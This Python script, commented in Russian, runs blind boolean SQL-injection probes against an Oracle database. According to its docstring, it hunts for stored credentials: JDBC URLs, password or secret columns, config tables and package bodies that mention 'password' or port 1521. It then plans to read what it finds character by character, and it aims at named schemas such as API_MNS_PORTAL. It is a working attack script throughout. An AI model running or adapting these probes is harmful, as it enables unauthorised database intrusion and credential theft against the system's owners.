"""Дешёвые точечные пробы по словарю: где именно лежат учётные данные.

Каждая проба — один запрос и один бит ответа, поэтому сначала идут
самые селективные условия (полный JDBC-URL, пароль в колонке, таблица
настроек), и только потом — посимвольное чтение найденного места.

    python3 cred_probe3.py
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

DATA = '/vercel/share/v0-project/data/grp'

PROBES = [
    ("исходники: полный JDBC-URL", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc:oracle')!=0)"),
    ("исходники: jdbc в схеме API", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE OWNER='API_MNS_PORTAL' AND INSTR(TEXT,'jdbc')!=0)"),
    ("исходники: jdbc в схеме SYS", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE OWNER='SYS' AND INSTR(TEXT,'jdbc')!=0)"),
    ("исходники: password в схеме SYS", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE OWNER='SYS' AND INSTR(TEXT,'password')!=0)"),
    ("колонки: %PASSW%", "EXISTS(SELECT 1 FROM ALL_TAB_COLUMNS WHERE COLUMN_NAME LIKE '%PASSW%')"),
    ("колонки: %CRED% или %SECRET%", "EXISTS(SELECT 1 FROM ALL_TAB_COLUMNS WHERE COLUMN_NAME LIKE '%CRED%' OR COLUMN_NAME LIKE '%SECRET%')"),
    ("колонки: %CONN% или %JDBC% или %DSN%", "EXISTS(SELECT 1 FROM ALL_TAB_COLUMNS WHERE COLUMN_NAME LIKE '%CONN%' OR COLUMN_NAME LIKE '%JDBC%' OR COLUMN_NAME LIKE '%DSN%')"),
    ("колонки: %LOGIN%", "EXISTS(SELECT 1 FROM ALL_TAB_COLUMNS WHERE COLUMN_NAME LIKE '%LOGIN%')"),
    ("таблицы: настройки", "EXISTS(SELECT 1 FROM ALL_TABLES WHERE TABLE_NAME LIKE '%CONFIG%' OR TABLE_NAME LIKE '%SETTING%' OR TABLE_NAME LIKE '%PARAM%' OR TABLE_NAME LIKE '%OPTION%')"),
    ("таблицы: пользователи", "EXISTS(SELECT 1 FROM ALL_TABLES WHERE TABLE_NAME LIKE '%USER%' OR TABLE_NAME LIKE '%ACCOUNT%')"),
    ("схемы: API*", "EXISTS(SELECT 1 FROM ALL_USERS WHERE USERNAME LIKE 'API%')"),
    ("схемы: ORACLE*", "EXISTS(SELECT 1 FROM ALL_USERS WHERE USERNAME LIKE 'ORACLE%')"),
    ("объекты: пакет с LOGIN в имени", "EXISTS(SELECT 1 FROM ALL_OBJECTS WHERE OBJECT_TYPE='PACKAGE' AND OBJECT_NAME LIKE '%LOGIN%')"),
    ("объекты: пакет с DB в имени", "EXISTS(SELECT 1 FROM ALL_OBJECTS WHERE OBJECT_TYPE='PACKAGE' AND OBJECT_NAME LIKE '%DB%')"),
    ("объекты: пакет с CONN в имени", "EXISTS(SELECT 1 FROM ALL_OBJECTS WHERE OBJECT_TYPE='PACKAGE' AND OBJECT_NAME LIKE '%CONN%')"),
    ("объекты: тело пакета с 'password'", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'password')!=0)"),
    ("объекты: тело пакета с 'PASSWORD'", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'PASSWORD')!=0)"),
    ("объекты: тело пакета с 'IDENT'", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'IDENT')!=0)"),
    ("объекты: тело пакета с 'DBMS_SESSION'", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'DBMS_SESSION')!=0)"),
    ("объекты: тело пакета с '1521'", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'1521')!=0)"),
    ("объекты: тело пакета с 'edeclfl'", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'edeclfl')!=0)"),
]


def main():
    out = {}
    for name, cond in PROBES:
        try:
            value = truth(cond, anchored=True)
        except Exception as exc:  # noqa: BLE001
            value = 'ошибка: %s' % str(exc)[:60]
        out[name] = value
        print('  %-42s -> %s' % (name, value), flush=True)
    path = os.path.join(DATA, 'cred_probe3.json')
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
